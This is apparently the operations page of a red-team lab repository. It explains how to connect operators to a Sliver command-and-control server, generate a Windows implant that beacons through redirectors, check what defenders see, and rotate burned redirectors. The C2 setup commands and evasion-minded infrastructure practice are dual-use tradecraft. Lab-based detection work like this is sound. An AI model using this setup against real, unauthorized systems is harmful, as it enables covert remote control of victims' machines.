# Operations

Day-to-day use once the lab is standing. Everything here assumes a current
`SCOPE.md` and targets only hosts named in it.

## Connecting as an operator

The team server runs Sliver in multiplayer mode. Each operator gets a config
generated during stand-up:

```bash
sliver-client import ./operators/<name>.cfg
sliver-client
```

Operators reach the server over the lab VPN (management plane), not through the
redirectors. The redirector path is for implants only.

## Generating an implant for the lab

Point the implant at the **C2 domain** (the redirector), never at the team
server directly. The listener on the server is HTTP(S) bound to the tunnel
interface; the redirector terminates TLS for the public domain.

```
# inside sliver-client, against a lab target only
https --lhost <tunnel-ip> --lport 8443
generate --http https://<c2-domain> --os windows --arch amd64 --save ./stage/
```

The path and headers the implant uses must match what the redirector admits —
that pairing lives in [`profiles/lab-http-c2.json`](../profiles/lab-http-c2.json)
and the nginx template reads from the same values.

## Checking what a defender would see

This is the part the lab is actually for. With the HomeLab observability stack
watching the target VLAN:

- Confirm the beacon shows up in network telemetry on the interval and jitter
  you configured.
- Confirm the redirector sends scanner/browser traffic to the decoy and that
  only profile-matching requests appear in the team server logs.
- Run the implant's commands past
  [opseclint](https://github.com/ezekiellabs/opseclint) to see which techniques
  are loud and which host telemetry they generate.

A detection that fires here is validated against real traffic, which is the
whole point.

## When a redirector is burned

Treat it as routine, not as an incident. See
[`runbooks/rotate-a-burned-redirector.md`](./runbooks/rotate-a-burned-redirector.md).
Short version: destroy it in Terraform, apply a new one, re-run the redirector
playbook, update the implant's domain if the old one is also burned. The team
server never moved.

## Logging and hygiene

- The team server keeps its own session history; back it up on the lab side, not
  on a redirector.
- Loot and downloads stay in `.gitignore`d paths and never reach the repo.
- Rotate operator configs if one is suspected; `teamserver.yml` can regenerate
  them.
